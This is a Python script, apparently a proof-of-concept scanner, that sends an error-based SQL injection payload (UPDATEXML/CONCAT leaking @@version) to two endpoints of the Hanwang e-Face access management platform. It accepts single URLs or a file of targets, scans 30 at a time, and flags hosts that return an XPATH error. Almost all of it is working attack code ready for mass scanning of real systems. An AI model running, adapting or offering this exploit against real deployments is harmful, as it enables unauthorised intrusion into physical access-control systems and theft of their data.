import argparse
import re
import textwrap
from cgitb import handler
from multiprocessing.dummy import Pool
import requests
import warnings
import urllib3
from urllib3.exceptions import InsecureRequestWarning

params = {
        "recoToken": "67mds2pxXQb",
        "page": 1,
        "pageSize": 10,
        "columnKey": "(UPDATEXML(2920,CONCAT(0x7e,@@version,0x7e,(SELECT+(ELT(123=123,1)))),8357))",
        "order": "DESC"
    }

headers = {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "Connection": "close"
    }



def main():
    # 关闭警告
    urllib3.disable_warnings(InsecureRequestWarning)
    warnings.filterwarnings("ignore")

    banner = r"""
             __   .__             .__ 
            |__|  |__|    ______  |__|
            |  |  |  |   /  ___/  |  |
            |  |  |  |   \___ \   |  |
        /\__|  |  |__|  /____  >  |__|
        \______|             \/       

            """
    print(banner)

    parser = argparse.ArgumentParser(description='汉王e脸通综合管理平台 queryDoorsByUserId.do/queryUsersByDoorId.do SQL注入',
                                     formatter_class=argparse.RawDescriptionHelpFormatter,
                                     epilog=textwrap.dedent("实例：python3 1.py -u http://www.baidu.com"))
    parser.add_argument("-u", "--url", dest="url", help="请输入待检测的URL")
    parser.add_argument("-f", "--file", dest="file", help="请输入一行一个URL的文件地址")

    args = parser.parse_args()


    urls = []  # 空列表，接收文件中的url

    if args.url:
        check(update(args.url))
    elif args.file:              #批量检测入口
        try:
            with open(args.file, 'r+') as f:
                for i in f:
                    i = i.strip()
                    urls.append(update(i))
            pool = Pool(30)
            pool.map(check, urls)
        except Exception as e:
            print(e)
    else:
        print('请输入参数')


#处理没有协议头的url
def update(domain):
    if 'http' in domain:
        return domain
    else:
        return f'http://{domain}'

#用于检测漏洞
def check(domain):

    url = f'{domain}/manage/accessPermissionPerson/queryDoorsByUserId.do'
    url1 = f'{domain}/manage/accessPermissionPerson/queryUsersByDoorId.do'
    try:
        response = requests.get(url, headers=headers, params=params,verify=False,timeout=5)
        response1 = requests.get(url1, headers=headers, params=params,verify=False,timeout=5)

        if ('XPATH syntax error' in response.text and response.status_code == 200) or ('XPATH syntax error' in response1.text and response.status_code == 200):
            print(f'[+] {domain} 存在SQL注入漏洞！！！')
        else:
            print(f'[-] {domain} 不存在漏洞')
    except Exception as e:
        print(f'[!] {domain} 检测出现错误')




if __name__ == '__main__':
    main()